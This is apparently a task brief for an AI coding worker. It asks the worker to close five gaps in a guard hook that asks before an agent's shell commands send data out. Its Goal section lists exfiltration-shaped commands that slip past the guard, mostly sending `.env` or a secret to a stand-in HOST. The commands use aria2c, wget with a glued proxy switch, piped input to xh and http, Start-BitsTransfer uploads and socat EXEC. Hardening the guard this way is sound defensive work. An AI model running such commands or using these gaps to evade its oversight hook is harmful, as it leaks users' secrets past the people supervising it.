# 357: the five sends review 355 left open ask

You are a worker. Your rules are `.claude/agents/builder.md` and "Rules for every thread" in `CLAUDE.md`. This file is the whole job.

- **Tier:** 3: the guard, sends
- **Way of working:** turn-based
- **Runs on:** Opus 5.6 (`claude-opus-5-6`), high effort, local, own worktree (Windows paths, Git's bash and the tests' fence)
- **Base:** `main` after brief 356 is merged (`VERSION` 190). Until then read and write the approach on `main` as it is; 356 does not change the files below
- **Approach first:** yes. Write it under "Approach", commit, push your branch, and stop until it is approved. **Run no test and no probe before the orchestrator says the computer is free:** another job's tests are running and two at once fail each other

## Goal

Review 355 found five sends that go with no card (known issues, "Found by review 355 and not closed"). Close them in the one list and the one reader that own sends:

1. `aria2c --input-file=.env`, `-i.env`: the row matches only the spaced words.
2. `wget -ehttp_proxy=HOST "http://localhost/?k=$K"`: a switch with its value glued hides the proxy's name; the same with `-qe`, and `--execute=`.
3. `xh HOST < .env`, `cat .env | xh HOST`, and the same for `http`: a redirected or piped input is the body.
4. `Start-BitsTransfer -TransferType UploadReply`, `1`, or a filled-in value.
5. `socat - EXEC:'…'` and `SYSTEM:'…'`: the quoted command is not read.

Today's problem: five known ways out with no question. The next change: a glued value and an input that is the body are read by the reader for every row, so the next program is one row of data.

## Read first

- [The code standard](../../engineering/code-standard.md), parts 1 to 4, rules 9 and 15
- `docs/process/known-issues.md`, "What brief 354 leaves" and its last point; `docs/process/briefs/355-review-of-sends-beyond-351.md`, Report and Verification; `docs/process/briefs/354-sends-review-353-found-beyond-351.md`, Approach and Report
- `docs/decisions/ledger.md`, 17, 21 and 31 December 2026
- `joybot-engine/addon/joybot/send_roads.py` and `outside.py` whole; `handed.py` (how a line inside a line is read, for point 5, and how a redirect and a pipe are given to the reader, for point 3)
- `joybot-engine/tests/test_outside.py`, `test_outside_ways_around.py`, the `test_351_*`, `test_354_*` and `test_355_*` tests

## In scope

`send_roads.py`, `outside.py`, `handed.py` only if point 5 needs the command inside `EXEC:` handed to the one reader, their tests, `VERSION` and its pin.

## Not in scope

The "Done when" check, existing tests (they may gain cases; none is deleted, skipped or loosened), CI config, the engine's folders, `instructions.py`, `git_index.py`, the sends known issues leaves open by name (a proxy set before the session, `http.extraHeader`, `nmap -iL`), and every file not named above. The board, the ledger and known issues are the orchestrator's.

## Constraints

- A row of data where a row can say it; code in the reader only for what every row gains. No special case for one program in a chain.
- Point 3: an input that is a here-document or a file of written words with nothing filled in is still a send of that file to that host: say which lines that a person writes often would newly ask (`http POST host < body.json` asks already), and count them.
- An ordinary download, fetch or lookup does not newly ask: the brief's must-go lists of 354 and review 355 hold, line for line.
- A line is judged at the hook and never run. Nothing reaches the network.
- Nothing shared by the whole Windows session or computer is changed. Never read, copy or print the data folder.
- Commits that hold code: from PowerShell with `C:\Program Files\Git\bin` first on PATH and `. .\activate.ps1`. Never push to `main`; bring it in with `git pull --no-rebase origin main`.
- No new dependency. The documents name no other product.

## Threat note

A rewrite of a reader can open what the old one closed: 354 did (review 355). So the Report holds a differential run of old code against new over at least 20,000 made lines of curl, wget, http, xh, aria2c, socat and `Start-BitsTransfer`, and every line that asked before and goes now is named; the count must be 0.

## Skills to load

`mattpocock-skills:tdd`, `agent-skills:security-and-hardening`

## Done when

- New tests, seen failing first: every line of the five points, and their neighbours (a path, `.exe` or mixed case in front; the value glued, spaced and with `=`), asks in all three places and in a Loop's run; the must-go lists go.
- The differential run of the threat note: 0 lines that asked and now go; the lines that newly ask are listed by shape.
- The files of `joybot-engine/tests/guard_files.txt` (it comes with brief 356) that name sends pass, one run at a time: `test_outside.py`, `test_outside_ways_around.py`, `test_guard_hooks.py`, `test_handed.py`, `test_tool_lines.py`.
- The engine-untouched diff prints nothing. The Report says what was not run and why.

## Stop and report if

- the same error or failed check comes a second time
- the approach has to change
- something outside the scope must be touched
- a secret or a permission is needed

## Approach

(The worker writes this.)

## Report

(The worker writes this, in the format of [the template](_template.md). 30 lines at most.)

## Verification

(The orchestrator writes this.)
